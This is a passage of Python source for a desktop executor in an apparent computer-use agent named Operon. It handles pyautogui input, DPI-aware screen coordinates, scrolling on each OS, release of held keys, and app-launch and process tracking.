"""Desktop executor for full-screen computer-use automation.

DPI and click-coordinate pipeline notes live in ``executor/dpi.py`` (KAN-90).
"""

from __future__ import annotations

import asyncio
import ctypes
import logging
import os
import shutil
import subprocess
import sys
import time
from collections.abc import Awaitable, Callable, Iterable
from pathlib import Path
from types import SimpleNamespace
from typing import TYPE_CHECKING, Any, overload
from uuid import uuid4

import mss
import mss.tools
import pyperclip
from PIL import Image

from operon.agent.app_catalog import APP_LAUNCH_TARGETS
from operon.agent.perception.change_note import ChangeNoteBuffer
from operon.agent.perception.screen_diff import (
    BLANK_VARIANCE_THRESHOLD,
    WIDE_REGION_RADIUS,
    dominant_color,
    first_blank_point,
    is_plain_background,
    reset_click_candidates,
)
from operon.agent.perception.settle import signature_from_rgb
from operon.agent.perception.smart_capture import SmallFrameBuffer
from operon.agent.structure import structure_enabled
from operon.agent.structure.backend import StructureBackend
from operon.core.held_keys import (
    held_key_pyautogui,
    held_key_refusal,
    holding_phrase,
    hover_refusal,
)
from operon.core.key_names import (
    blocked_chord,
    blocked_chord_message,
    empty_key_message,
    hotkey_keys,
    normalize_key,
    unknown_key_message,
    unknown_keys,
)
from operon.core.launch_env import launch_env as _launch_env
from operon.core.paths import desktop_artifacts_dir, safe_run_dir
from operon.core.secret_text import (
    note_step_frame,
    register_typed_secret,
)
from operon.core.settings import get_settings
from operon.core.vault import SecretError, redact, resolve_for_type
from operon.executor import dpi, screen_grab, sendinput
from operon.executor.batch_detail import batch_blocked_fields, batch_failure_fields
from operon.executor.scroll_units import WIN_WHEEL_DELTA, wheel_clicks

if TYPE_CHECKING:
    from operon.agent.artifacts.screen_recorder import ScreenRecorder

# OPERON_DPI_AWARE: pyautogui calls SetProcessDPIAware() when imported, which locks the process
# at system-aware for good. Per-monitor-v2 has to be set first, so this runs before that import.
dpi.apply_awareness_early()

try:
    import pyautogui
except Exception as exc:  # pragma: no cover - exercised on headless CI
    _PYAUTOGUI_IMPORT_ERROR = exc

    def _unavailable(*_args, **_kwargs):
        raise RuntimeError("pyautogui is unavailable in this environment") from _PYAUTOGUI_IMPORT_ERROR

    pyautogui = SimpleNamespace(
        FAILSAFE=True,
        PAUSE=0,
        click=_unavailable,
        doubleClick=_unavailable,
        rightClick=_unavailable,
        write=_unavailable,
        press=_unavailable,
        hotkey=_unavailable,
        keyDown=_unavailable,
        keyUp=_unavailable,
        moveTo=_unavailable,
        mouseDown=_unavailable,
        mouseUp=_unavailable,
        scroll=_unavailable,
    )

from operon.models.capture import CaptureFrame  # noqa: E402
from operon.models.common import FailureCategory, LoopStage  # noqa: E402
from operon.models.execution import (  # noqa: E402
    DRAG_BUTTON_WENT_DOWN,
    ExecutedAction,
    ExecutionAttemptTrace,
    ExecutionTrace,
)
from operon.models.policy import ActionType, AgentAction  # noqa: E402

from .browser import Executor  # noqa: E402

logger = logging.getLogger(__name__)

# Windows-only: pass to subprocess.run/Popen so the spawned process does NOT
# allocate a conhost.exe console window — that flash steals focus from the
# user's foreground app on every taskkill / app-launch invocation. 0 on
# non-Windows is a no-op (creationflags is ignored outside win32).
_NO_CONSOLE = 0
_NEW_CONSOLE = 0
if sys.platform == "win32":
    _NO_CONSOLE = subprocess.CREATE_NO_WINDOW
    _NEW_CONSOLE = subprocess.CREATE_NEW_CONSOLE
# Console apps launched with _NO_CONSOLE run with no window at all; they need a console of their own.
_CONSOLE_APPS = frozenset({"cmd.exe", "powershell.exe"})
_MOUSEEVENTF_HWHEEL = 0x01000
# How long a launch has to put a window on screen before it counts as failed.
_LAUNCH_CONFIRM_TIMEOUT_S = 8.0
_LAUNCH_POLL_INTERVAL_S = 0.25
# A launcher that exits non-zero may still have handed off to a running shell (explorer.exe).
_LAUNCH_EXIT_GRACE_S = 2.5
_LAUNCH_PIDS_CACHE_S = 1.0


def _image_pids(exe_name: str) -> frozenset[int] | None:
    """PIDs of running processes named ``exe_name``, or None when they can't be listed."""
    try:
        result = subprocess.run(
            ["tasklist", "/FI", f"IMAGENAME eq {exe_name}", "/FO", "CSV", "/NH"],
            capture_output=True, text=True, timeout=5,
            creationflags=_NO_CONSOLE,
        )
    except Exception:
        logger.debug("tasklist failed for %s", exe_name, exc_info=True)
        return None
    if result.returncode != 0:
        return None
    pids: set[int] = set()
    for line in (result.stdout or "").splitlines():
        # "notepad.exe","1234","Console","1","12,345 K"; no match prints an INFO line.
        fields = [field.strip('"') for field in line.strip().split('","')]
        if len(fields) >= 2 and fields[0].lower() == exe_name.lower() and fields[1].isdigit():
            pids.add(int(fields[1]))
    return frozenset(pids)


def _sample_box(virtual: dict, x: int, y: int, radius: int) -> dict[str, int]:
    """The (2*radius)-square around (x, y), kept inside the virtual screen.

    Desktop coordinates are virtual-screen coordinates: a monitor left of or above
    the primary one has negative x or y, so clamping to 0 would sample the wrong display.
    """
    size = radius * 2
    left = min(max(virtual["left"], x - radius), virtual["left"] + virtual["width"] - size)
    top = min(max(virtual["top"], y - radius), virtual["top"] + virtual["height"] - size)
    return {"left": left, "top": top, "width": size, "height": size}


# Pause between two wheel clicks. Sent back to back over a window that is not active yet, xfwm4 lost about 1 scroll
# in 20 a notch while it activated the window (KAN-451); 5 ms already lost none, so this is several times that.
_NOTCH_GAP_S = 0.03


@overload
def _off_corner(x: int, y: int) -> tuple[int, int]: ...
@overload
def _off_corner(x: int | None, y: int | None) -> tuple[int | None, int | None]: ...
def _off_corner(x: int | None, y: int | None) -> tuple[int | None, int | None]:
    """Where to put the pointer for an input aimed at (x, y): one pixel in from a screen corner, else (x, y) itself.
    pyautogui refuses every call while the pointer is in a corner (a person's emergency stop) and cannot tell who put
    it there, so Operon never does (KAN-494). A point past the edge counts where the OS would stop the pointer.
    No point (None) stays no point: pyautogui then uses the pointer where it is."""
    if x is None or y is None:
        return x, y
    corners = list(getattr(pyautogui, "FAILSAFE_POINTS", ()))
    if not corners or (0 < x < max(cx for cx, _ in corners) and 0 < y < max(cy for _, cy in corners)):
        return x, y
    at_x, at_y = x, y
    if (x, y) not in corners:  # a corner itself needs no look at the screen, whose size may have changed since
        try:
            with _mss() as sct:
                screen = sct.monitors[0]  # every monitor together
            at_x = min(max(x, screen["left"]), screen["left"] + screen["width"] - 1)
            at_y = min(max(y, screen["top"]), screen["top"] + screen["height"] - 1)
        except Exception:
            logger.debug("could not read the screen bounds", exc_info=True)
    if (at_x, at_y) not in corners:
        return x, y
    return at_x + (1 if at_x == 0 else -1), at_y + (1 if at_y == 0 else -1)


def _turn_wheel(turn: Callable[..., None], clicks: int, x: int, y: int) -> None:
    """Send ``clicks`` wheel clicks at (x, y): on Linux one at a time with ``_NOTCH_GAP_S`` between two, else in one call."""
    if not sys.platform.startswith("linux"):
        turn(clicks, x=x, y=y)
        return
    for i in range(abs(clicks)):
        if i:
            time.sleep(_NOTCH_GAP_S)
        turn(1 if clicks > 0 else -1, x=x, y=y)


# The most lines one macOS wheel event may carry: Apple advises -10 to +10, and pyautogui keeps to it as well.
_MAC_WHEEL_MAX = 10


def _turn_mac_wheel_sideways(clicks: int) -> None:
    """Turn the macOS wheel sideways where the pointer is; positive = right. Quartz counts the other way (a positive
    second wheel scrolls left, measured in KAN-529), so the sign is flipped here."""
    import Quartz  # comes with pyautogui, on macOS only

    left = -clicks
    while left:
        step = max(-_MAC_WHEEL_MAX, min(_MAC_WHEEL_MAX, left))
        event = Quartz.CGEventCreateScrollWheelEvent(None, Quartz.kCGScrollEventUnitLine, 2, 0, step)
        Quartz.CGEventPost(Quartz.kCGHIDEventTap, event)
        left -= step


def _hscroll(pixels: int, x: int, y: int) -> None:
    """Scroll sideways at (x, y) by a pixel amount (100 a notch); positive = right.
    pyautogui's hscroll scrolls vertically on Windows and gets the direction and the amount wrong on macOS, so send
    a horizontal wheel event there; the move before it is what pyautogui's emergency stop checks. On Linux each click moves the pointer itself."""
    x, y = _off_corner(x, y)
    clicks = wheel_clicks(pixels)
    if not sys.platform.startswith("linux"):
        pyautogui.moveTo(x, y)
    if sys.platform == "win32":
        ctypes.windll.user32.mouse_event(_MOUSEEVENTF_HWHEEL, 0, 0, clicks * WIN_WHEEL_DELTA, 0)
    elif sys.platform == "darwin":
        _turn_mac_wheel_sideways(clicks)
    else:
        _turn_wheel(pyautogui.hscroll, clicks, x, y)


_DEFAULT_DOUBLE_CLICK_S = 0.5  # Windows default; GNOME and XFCE use 0.4
_MAX_DOUBLE_CLICK_S = 2.0  # cap so an odd user setting can't stall a TYPE for seconds
_DOUBLE_CLICK_MARGIN_S = 0.1


def _double_click_interval_s() -> float:
    """The OS double-click time in seconds: two clicks closer than this count as one
    double-click. Windows reports the user's setting; elsewhere use the common default."""
    if sys.platform == "win32":
        try:
            ms = int(ctypes.windll.user32.GetDoubleClickTime())
            if ms > 0:
                return min(ms / 1000.0, _MAX_DOUBLE_CLICK_S)
        except Exception as exc:
            logger.debug("GetDoubleClickTime failed, using the default: %s", exc)
    return _DEFAULT_DOUBLE_CLICK_S


def _vscroll(pixels: int, x: int, y: int) -> None:
    """Scroll vertically at (x, y) by a pixel amount (100 a notch); positive = up.
    Windows takes 120 a notch, X11 and macOS whole clicks. On Windows the pointer moves to (x, y) first: Windows
    ignores the x and y of a wheel event sent without the move flag, so the wheel would turn wherever the pointer
    already is. X11 needs no move, because pyautogui presses each wheel button at (x, y), but it needs a pause between
    the clicks (``_turn_wheel``)."""
    x, y = _off_corner(x, y)
    clicks = wheel_clicks(pixels)
    turn = pyautogui.scroll
    if sys.platform == "win32":
        pyautogui.moveTo(x, y)
    _turn_wheel(turn, clicks * WIN_WHEEL_DELTA if sys.platform == "win32" else clicks, x, y)


def _mss():
    """Return an MSS context manager using the non-deprecated constructor when available."""
    factory = getattr(mss, "MSS", mss.mss)
    return factory()


def _startfile(path: str) -> None:
    """Open ``path`` with its Windows handler (``os.startfile``)."""
    if sys.platform != "win32":
        raise NotImplementedError("os.startfile is only available on Windows")
    os.startfile(path)


# Apps that must NEVER be terminated by cleanup or blocked by safety guards.
_PROTECTED_PROCESSES: set[str] = {
    "code", "code.exe",           # VS Code
    "devenv", "devenv.exe",       # Visual Studio
    "cursor", "cursor.exe",       # Cursor IDE
    "claude", "claude.exe",       # Claude Code
    "windsurf", "windsurf.exe",   # Windsurf IDE
    "explorer", "explorer.exe",   # Windows shell
    "cmd", "cmd.exe",
    "powershell", "powershell.exe",
    "wt", "wt.exe",              # Windows Terminal
    "python", "python.exe",
    "uvicorn",                    # Our own server
}

class HardwareBaselineError(RuntimeError):
    """Raised when the display hardware baseline check fails.

    Coordinate targeting is geometry-sensitive: a sub-minimum resolution or
    severely mismatched DPI scaling produces systematic drift that cannot be
    corrected at runtime.  Stop early rather than execute hallucinated clicks.
    """


def validate_display_baseline(*, require_min_resolution: tuple[int, int] = (1280, 720)) -> None:
    """Check DPI scaling and primary-monitor resolution against automation baseline.

    DPI scaling:            logs a CoordDriftWarning only when drift is really possible
                            (``dpi.drift_expected``: the process is DPI-unaware, or system-aware
                            with a monitor whose true DPI differs from the system's). A uniform
                            125 % or 150 % setup is fine and stays silent.
    Resolution < minimum:   raises HardwareBaselineError — too little screen space for
                            reliable element targeting.
    """
    if sys.platform != "win32":
        return

    # --- DPI scaling ---
    scale_pct: str | int = "?"
    try:
        system_dpi = dpi.get_system_dpi()
        scale_pct = round(system_dpi / 96 * 100)
        awareness = dpi.get_awareness()
        if dpi.drift_expected(awareness, system_dpi, dpi.enum_monitors()):
            logger.warning(
                "CoordDriftWarning: the process is %s-aware at %s%% system scale and a display's scale "
                "differs from what the process sees, so click coordinates can drift. "
                "Set OPERON_DPI_AWARE=on to fix it.",
                awareness,
                scale_pct,
            )
    except (AttributeError, OSError) as exc:
        logger.debug("validate_display_baseline: DPI check skipped: %s", exc)

    # --- Resolution ---
    try:
        with _mss() as sct:
            if not sct.monitors or len(sct.monitors) < 2:
                return
            primary = sct.monitors[1]
            w, h = primary["width"], primary["height"]
        min_w, min_h = require_min_resolution
        if w < min_w or h < min_h:
            raise HardwareBaselineError(
                f"Primary display resolution {w}x{h} is below the required minimum "
                f"{min_w}x{min_h}. Element targeting will be unreliable at this size. "
                "Increase your display resolution before running Operon."
            )
        logger.debug("Display baseline OK: %dx%d @ %d%% DPI", w, h, scale_pct)
    except HardwareBaselineError:
        raise
    except Exception as exc:
        logger.debug("validate_display_baseline: resolution check skipped: %s", exc)


def _set_dpi_awareness() -> None:
    """Set per-monitor DPI awareness at process startup on Windows.

    Must be called once before any window or HDC is created (done in __init__).
    Uses PMv2 (DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2, Win10 1607+) so each
    monitor's DPI is honoured independently. Falls back to PMv1 shcore, then the
    legacy v1 API, so older OS versions still get something sensible.
    """
    if sys.platform != "win32":
        return
    try:
        # PMv2: -4 == DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2 (Win10 1607+)
        # The handle must be passed pointer-sized; a plain int is 32-bit and the call fails.
        # It also fails (returns 0, no exception) when awareness was already fixed, e.g. by
        # pyautogui's import-time SetProcessDPIAware: dpi.warn_if_drifting() reports that (KAN-90).
        ctypes.windll.user32.SetProcessDpiAwarenessContext(ctypes.c_void_p(-4))
    except (AttributeError, OSError):
        try:
            ctypes.windll.shcore.SetProcessDpiAwareness(2)
        except (AttributeError, OSError):
            try:
                ctypes.windll.user32.SetProcessDPIAware()
            except (AttributeError, OSError):
                pass


def _foreground_monitor() -> dict | None:
    """Return the mss monitor dict for whichever display contains the foreground window.

    Falls back to None when the Win32 calls are unavailable (non-Windows, or the
    foreground window handle is 0). The caller should fall back to monitors[1].
    """
    if sys.platform != "win32":
        return None
    try:
        user32 = ctypes.windll.user32
        hwnd = user32.GetForegroundWindow()
        if not hwnd:
            return None
        # MONITOR_DEFAULTTONEAREST = 2
        hmon = user32.MonitorFromWindow(hwnd, 2)
        if not hmon:
            return None
        info = ctypes.create_string_buffer(40)
        ctypes.c_uint32.from_buffer(info, 0).value = 40  # cbSize
        if not user32.GetMonitorInfoA(hmon, info):
            return None
        # rcMonitor occupies bytes 4-20: left, top, right, bottom (4xint32). Match the
        # full rect: monitors can share a left edge or have negative origins (KAN-90).
        left, top, right, bottom = (ctypes.c_int32.from_buffer(info, 4 + i * 4).value for i in range(4))
        with _mss() as sct:
            # skip monitors[0] (the virtual combined display)
            return dpi.match_monitor(sct.monitors[1:], (left, top, right, bottom))
    except Exception as exc:
        logger.debug("_foreground_monitor: %s", exc)
    return None


def _foreground_window() -> int | None:
    """The handle of the window in front, or None off Windows or when there is none."""
    if sys.platform != "win32":
        return None
    try:
        return int(ctypes.windll.user32.GetForegroundWindow()) or None
    except Exception:
        return None


def _root_owner(hwnd: int) -> int | None:
    """The window at the root of ``hwnd``'s owner chain (GA_ROOTOWNER), or None."""
    if sys.platform != "win32":
        return None
    try:
        return int(ctypes.windll.user32.GetAncestor(hwnd, 3)) or None
    except Exception:
        return None


def _window_owner(hwnd: int) -> tuple[int | None, str]:
    """(process id, title) of a window; (None, "") when it cannot be read."""
    if sys.platform != "win32":
        return None, ""
    try:
        user32 = ctypes.windll.user32
        pid = ctypes.c_ulong(0)
        user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        buf = ctypes.create_unicode_buffer(256)
        user32.GetWindowTextW(hwnd, buf, 256)
        return (int(pid.value) or None), buf.value
    except Exception:
        return None, ""



def _visible_windows() -> frozenset[int] | None:
    """Handles of the visible, titled, uncloaked top-level windows; None when they
    cannot be listed (off Windows, or the call failed). Used only to report whether
    a launch took effect, never to choose a target."""
    if sys.platform != "win32":
        return None
    try:
        from ctypes import wintypes

        user32 = ctypes.windll.user32
        found: set[int] = set()

        def _visit(hwnd: int, _lparam: int) -> bool:
            if not user32.IsWindowVisible(hwnd) or user32.GetWindowTextLengthW(hwnd) == 0:
                return True
            cloaked = ctypes.c_int(0)
            try:  # DWMWA_CLOAKED = 14: a suspended Store app is "visible" but not on screen
                hresult = ctypes.windll.dwmapi.DwmGetWindowAttribute(hwnd, 14, ctypes.byref(cloaked), 4)
                if hresult != 0:  # the call failed: do not trust the value
                    cloaked.value = 0
            except Exception:
                cloaked.value = 0
            if not cloaked.value:
                found.add(int(hwnd))
            return True

        callback = ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM)(_visit)
        user32.EnumWindows(callback, 0)
        return frozenset(found)
    except Exception:
        logger.debug("_visible_windows failed", exc_info=True)
        return None



def _app_path(program: str) -> str | None:
    """The full path Windows registers for ``program`` under App Paths (HKCU, then
    HKLM), or None. Chrome, Edge and the Office apps live there, not on PATH. Read-only."""
    if sys.platform != "win32":
        return None
    name = program if Path(program).suffix else program + ".exe"
    try:
        import winreg
    except ImportError:
        return None
    key_path = rf"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{name}"
    for hive in (winreg.HKEY_CURRENT_USER, winreg.HKEY_LOCAL_MACHINE):
        try:
            with winreg.OpenKey(hive, key_path) as key:
                value, _kind = winreg.QueryValueEx(key, "")
        except OSError:
            continue
        path = os.path.expandvars(str(value).strip().strip('"'))  # REG_EXPAND_SZ
        if path and Path(path).exists():
            return path
    return None


def _executable_missing(command: str) -> bool:
    """True on Windows when a command launched through the shell names a program found
    neither on PATH nor under App Paths. URIs (ms-settings:) go through the shell
    handler and are not checked."""
    if sys.platform != "win32" or command.startswith("ms-"):
        return False
    program = command.split()[0]
    return shutil.which(program) is None and _app_path(program) is None


def _resolve_launch_command(command: str) -> str:
    """The command to run: a program off PATH but registered under App Paths runs by its
    full path. cmd.exe (the shell Popen uses) does not consult App Paths, so a bare
    "chrome" would fail there; resolving it ourselves is explicit and keeps the launcher's
    exit code and process handle meaningful, unlike ``start`` (always exits 0)."""
    if sys.platform != "win32" or command.startswith("ms-"):
        return command
    program, _, rest = command.partition(" ")
    if shutil.which(program) is not None:
        return command
    path = _app_path(program)
    if path is None:
        return command
    # Always quoted (list2cmdline only quotes a path with spaces), so cmd never splits a path.
    return f'"{path}"' + (" " + rest if rest else "")


# Actions that write to whatever window is in front; the focus guard (KAN-92) covers these.
_FOCUS_GUARDED_ACTIONS = frozenset({
    ActionType.CLICK,
    ActionType.DOUBLE_CLICK,
    ActionType.TRIPLE_CLICK,
    ActionType.RIGHT_CLICK,
    ActionType.TYPE,
    ActionType.PRESS_KEY,
    ActionType.HOTKEY,
    ActionType.DRAG,
    ActionType.SCROLL,
})


def _window_rect(hwnd: int) -> tuple[int, int, int, int] | None:
    """(left, top, width, height) of a window in virtual-screen pixels, or None."""
    if sys.platform != "win32":
        return None
    try:
        from ctypes import wintypes

        rect = wintypes.RECT()
        if not ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect)):
            return None
        return (rect.left, rect.top, rect.right - rect.left, rect.bottom - rect.top)
    except Exception:
        return None


def _bring_to_front(hwnd: int) -> bool:
    """Put *hwnd* back in front. False when it is gone or already in front."""
    if sys.platform != "win32":
        return False
    try:
        user32 = ctypes.windll.user32
        if not user32.IsWindow(hwnd) or user32.GetForegroundWindow() == hwnd:
            return False
        if user32.IsIconic(hwnd):
            user32.ShowWindow(hwnd, 9)  # SW_RESTORE
        # Windows only lets the process that had the last input change the foreground
        # window; a tap of Alt counts as that input.
        user32.keybd_event(0x12, 0, 0, 0)  # VK_MENU down
        user32.keybd_event(0x12, 0, 0x0002, 0)  # VK_MENU up
        user32.BringWindowToTop(hwnd)
        return bool(user32.SetForegroundWindow(hwnd))
    except Exception as exc:
        logger.debug("_bring_to_front: %s", exc)
        return False


# PyAutoGUI expects lowercase key names; ``normalize_key`` folds every spelling in the shared key table
# (``KEYS`` in core/key_names.py, KAN-339) to them. The one difference from OSWorld is deliberate: the
# table's canonical name for Escape is "esc" (what the VM's keyboard knows), but pyautogui's own name,
# and what this executor has always pressed, is "escape" (KAN-324).
_PYAUTOGUI_KEY_OVERRIDES: dict[str, str] = {"escape": "escape", "esc": "escape"}


def _normalize_key_pyautogui(key: str) -> str:
    return _PYAUTOGUI_KEY_OVERRIDES.get(key.strip().lower(), normalize_key(key))


def _unknown_keys(keys: list[str]) -> list[str]:
    """Key names pyautogui would silently ignore (it presses nothing for them)."""
    known = getattr(pyautogui, "KEYBOARD_KEYS", None)
    return unknown_keys(keys, known)


def _held_keys(action: AgentAction) -> tuple[list[str], str | None]:
    """The pyautogui names of the keys ``action`` holds down, and a refusal naming any key that
    is not a modifier (KAN-292): a shift-click must never run as a plain click. A hover holds
    nothing, so keys on it are refused too."""
    refusal = hover_refusal(action.modifiers) if action.action_type is ActionType.HOVER else None
    refusal = refusal or held_key_refusal(action.modifiers, action.action_type.value.replace("_", " "))
    if refusal is not None:
        return [], refusal
    return [held_key_pyautogui(key) for key in action.modifiers or []], None


def _with_keys_held(keys: list[str], fn: Callable[..., Any], *args: Any, **kwargs: Any) -> Any:
    """Run ``fn`` with ``keys`` held down; release them in reverse order even when it
    raises, so a failed click never leaves a key stuck."""
    pressed: list[str] = []
    try:
        for key in keys:
            # Recorded before the press: a stop may land after the key went down but before keyDown
            # returned, and keyUp on a key that is not down is harmless.
            pressed.append(key)
            pyautogui.keyDown(key)
        return fn(*args, **kwargs)
    finally:
        if pressed:
            _release_held(pressed)


def _unchecked(fn: Callable[..., Any]) -> Callable[..., Any]:
    """pyautogui's own ``fn`` without its fail-safe corner check. A release must run with the
    pointer in a corner too, or the key or button stays down. ``functools.wraps`` in pyautogui's decorator exposes the undecorated function as ``__wrapped__``, so the check is skipped for
    this one call and the process-wide FAILSAFE flag is never written. A pyautogui without
    ``__wrapped__`` (a newer release that dropped it) still works, but through the checked
    function, which can raise in a corner: that is logged so the change is noticed."""
    wrapped = getattr(fn, "__wrapped__", None)
    if wrapped is None:
        logger.warning(
            "pyautogui.%s has no __wrapped__: calling the fail-safe-checked function",
            getattr(fn, "__name__", "a function"),
        )
        return fn
    return wrapped


def _release_mouse() -> None:
    _unchecked(pyautogui.mouseUp)()


def _drag_gesture(x: int, y: int, x_end: int, y_end: int, went_down: list[bool] | None = None) -> None:
    """Press at (x, y), move to the drop point, release. Explicit mouseDown/moveTo/mouseUp is
    reliable on Windows, where dragTo can fail under DPI scaling or focus issues. Runs in one
    worker thread so the keys held around it are released even if the run is stopped. The
    button is released without the fail-safe check, so a drop in a screen corner (0, 0) cannot
    leave it down. ``went_down`` gets an entry once mouseDown is attempted, so the caller can
    say that something may have been dragged or dropped (KAN-469)."""
    x, y = _off_corner(x, y)
    x_end, y_end = _off_corner(x_end, y_end)
    pressed = False
    try:
        pyautogui.moveTo(x, y)
        time.sleep(0.15)
        pressed = True
        if went_down is not None:
            went_down.append(True)
        pyautogui.mouseDown()
        time.sleep(0.1)
        pyautogui.moveTo(x_end, y_end, duration=0.6)
        time.sleep(0.1)
    except BaseException:
        if pressed:
            try:
                _release_mouse()
            except Exception:  # the original failure matters more
                logger.warning("could not release the mouse button", exc_info=True)
        raise
    _release_mouse()
    time.sleep(0.3)


# Releasing a held key can fire a shortcut the click never meant. On Windows a lone win or alt
# opens the Start menu or focuses the menu bar, and other desktops may also react to a lone tap
# of those keys, so `_mask_key` taps ctrl first on every platform. Only the shift
# cases are Windows-only: ctrl+shift or alt+shift (released with nothing in between) switches the
# keyboard layout, and five shift presses in a row open the Sticky Keys prompt. Any other key
# pressed while they are still down breaks each of those.
# On GitHub's Windows runner: the win mask is proven needed. Alt, the Sticky Keys count and the
# layout pairs left no trace without the mask there, so those masks are kept as safeguards for real
# desktops (not reproduced on the runner) (KAN-292).
def _is_windows() -> bool:
    return sys.platform == "win32"


# The key tapped before a shift is released on Windows: virtual key 0xE8 is unassigned, so no
# application reacts to it (AutoHotkey taps the same key as its own mask). F15 is a real key
# that apps and global hotkeys receive, so it is only the fallback when ctypes cannot send 0xE8.
_UNASSIGNED_VK = 0xE8
_KEYEVENTF_KEYUP = 0x0002
_MASK_UNASSIGNED = "vk-e8"
_MASK_FALLBACK = "f15"


def _keybd_event() -> Callable[..., Any]:
    """``user32.keybd_event`` (Windows only; raises elsewhere, which selects the fallback key)."""
    if sys.platform != "win32":
        raise OSError("keybd_event is only available on Windows")
    import ctypes

    return ctypes.windll.user32.keybd_event


def _mask_key(pressed: list[str]) -> str | None:
    """The key to tap just before ``pressed`` is released, or None when no hotkey could fire.
    With shift held on Windows an unassigned key is tapped (a ctrl tap beside shift would
    itself be ctrl+shift); a lone win or alt gets a ctrl tap, which makes it part of a chord."""
    held = set(pressed)
    if "shift" in held and _is_windows():
        return _MASK_UNASSIGNED
    if held & {"win", "alt"} and "ctrl" not in held:
        return "ctrl"
    return None


def _tap(name: str, down: Callable[[], Any], up: Callable[[], Any]) -> None:
    """Press then release one key. The release is in its own ``finally``, so a stop that lands
    after the key went down (but before ``down`` returned) still lets go of it; a release that
    itself fails is logged, never raised past the held keys that still have to be released."""
    try:
        down()
    finally:
        try:
            up()
        except Exception:  # the held keys are still released after this
            logger.warning("could not release mask key %s", name, exc_info=True)


def _tap_mask(mask: str, key_down: Callable[..., Any], key_up: Callable[..., Any]) -> None:
    if mask == _MASK_UNASSIGNED:
        try:
            keybd_event = _keybd_event()
            _tap(
                "0xE8",
                lambda: keybd_event(_UNASSIGNED_VK, 0, 0, 0),
                lambda: keybd_event(_UNASSIGNED_VK, 0, _KEYEVENTF_KEYUP, 0),
            )
            return
        except Exception:  # fall back to a key pyautogui can press
            logger.warning("could not tap virtual key 0xE8; using %s as the mask key", _MASK_FALLBACK, exc_info=True)
            mask = _MASK_FALLBACK
    _tap(mask, lambda: key_down(mask), lambda: key_up(mask))


def _release_held(pressed: list[str]) -> None:
    # keyUp runs pyautogui's fail-safe corner check first and raises with the pointer in a
    # corner, which would leave the keys down: release through the unchecked function.
    key_up = _unchecked(pyautogui.keyUp)
    key_down = _unchecked(pyautogui.keyDown)
    mask = _mask_key(pressed)
    try:
        if mask is not None:
            try:
                _tap_mask(mask, key_down, key_up)
            except Exception:  # the release below still matters most
                logger.warning("could not tap the mask key", exc_info=True)
    finally:
        for key in reversed(pressed):
            try:
                key_up(key)
            except Exception:  # release the rest regardless
                logger.warning("could not release held key %r", key, exc_info=True)


class DesktopExecutor(Executor):
    """Desktop executor using pyautogui/mss for full-screen automation."""

    # Hard floor/ceiling for the adaptive servo threshold (pixel²).
    # Floor prevents the threshold from collapsing so low that every click aborts.
    # Ceiling prevents it from growing so high that genuinely blank regions pass.
    _SERVO_THRESHOLD_MIN: float = 8.0
    _SERVO_THRESHOLD_MAX: float = 80.0
    _SERVO_THRESHOLD_DEFAULT: float = BLANK_VARIANCE_THRESHOLD

    def __init__(
        self,
        *,
        artifact_dir: str | Path | None = None,
        type_interval: float = 0.03,
        post_action_delay: float = 0.15,
        post_launch_delay: float = 0.8,
    ) -> None:
        self._artifact_dir = Path(artifact_dir) if artifact_dir is not None else desktop_artifacts_dir()
        self._artifact_dir.mkdir(parents=True, exist_ok=True)
        self._type_interval = type_interval
        self._post_action_delay = post_action_delay
        self._change_notes = ChangeNoteBuffer()
        self._small_frames = SmallFrameBuffer()
        self._post_launch_delay = post_launch_delay
        self._current_run_id: str | None = None
        self._launched_processes: dict[str, list[subprocess.Popen]] = {}
        self._secrets_used: dict[str, set[str]] = {}  # run_id → secret values typed (KAN-103), masked on clipboard reads
        self._launched_app_names: dict[str, list[str]] = {}  # run_id → exe names for taskkill fallback
        # run_id → exe name → PIDs of that image already running before the run first
        # launched it. Cleanup kills only newer PIDs, never the user's own windows.
        # run_id -> exe name -> PIDs of that image that appeared during one of the run's launches
        self._owned_pids: dict[str, dict[str, set[int]]] = {}
        # Set by the loop around a batch: checked before each later child, returns
        # why it must not run (e.g. the run was stopped), or None.
        self.batch_child_check: Callable[[AgentAction], Awaitable[str | None]] | None = None
        self._run_recorders: dict[str, ScreenRecorder] = {}   # run_id → ScreenRecorder
        self._run_video_paths: dict[str, Path] = {}   # run_id → final video path
        # Runs whose apps close as soon as the run ends (front-door runs ask for this).
        # Benchmarks leave it off: they grade the machine first, then call cleanup_run.
        self._close_when_done: set[str] = set()
        # run_id -> the window in front after the run's last action: the one it works in.
        self._work_windows: dict[str, int] = {}
        # What the last context_reset/session_reset pressed, clicked or skipped (for the run trace).
        self.last_reset_actions: list[str] = []
        # OPERON_FOCUS_GUARD: (hwnd, pid, title) of the window in front when the model last saw the screen.
        # Armed only by the loop's capture, spent by the first action after it. Our own
        # post-action captures must not re-arm it: windows opened by the agent's actions are not stolen.
        self._focus_ref: tuple[int, int | None, str] | None = None

        _set_dpi_awareness()
        if not get_settings().test_safe_mode:
            dpi.warn_if_drifting()
            validate_display_baseline()
            self._noise_floor, self._servo_threshold = self._calibrate_servo_threshold()
        else:
            self._noise_floor = 0.0
            self._servo_threshold = self._SERVO_THRESHOLD_DEFAULT
        logger.debug(
            "servo_threshold calibrated: noise_floor=%.2f threshold=%.2f",
            self._noise_floor, self._servo_threshold,
        )
        pyautogui.FAILSAFE = True
        pyautogui.PAUSE = 0

    _structure_backend: StructureBackend | None = None

    @property
    def structure_backend(self) -> StructureBackend | None:
        """The Windows UI Automation backend (KAN-275), only when a structure switch is on and on Windows."""
        if not structure_enabled() or sys.platform != "win32":
            return None
        if self._structure_backend is None:
            from operon.executor.windows_uia import WindowsUiaBackend

            self._structure_backend = WindowsUiaBackend()
        return self._structure_backend

    def set_current_run_id(self, run_id: str) -> None:
        """Set the active run ID so launched processes are tracked per run."""
        self._current_run_id = run_id

    def _calibrate_servo_threshold(self) -> tuple[float, float]:
        """Sample 5 random 100×100 px desktop crops to establish the Idle Noise Floor.

        The noise floor is the mean pixel variance of a visually 'idle' desktop —
        i.e., textured wallpaper, taskbar icons, or anti-aliased text that create
        genuine non-zero variance even in regions with no interactive elements.

        Threshold scaling rules:
        - High-contrast / very low noise floor (< 5 px²): desktop is mostly flat
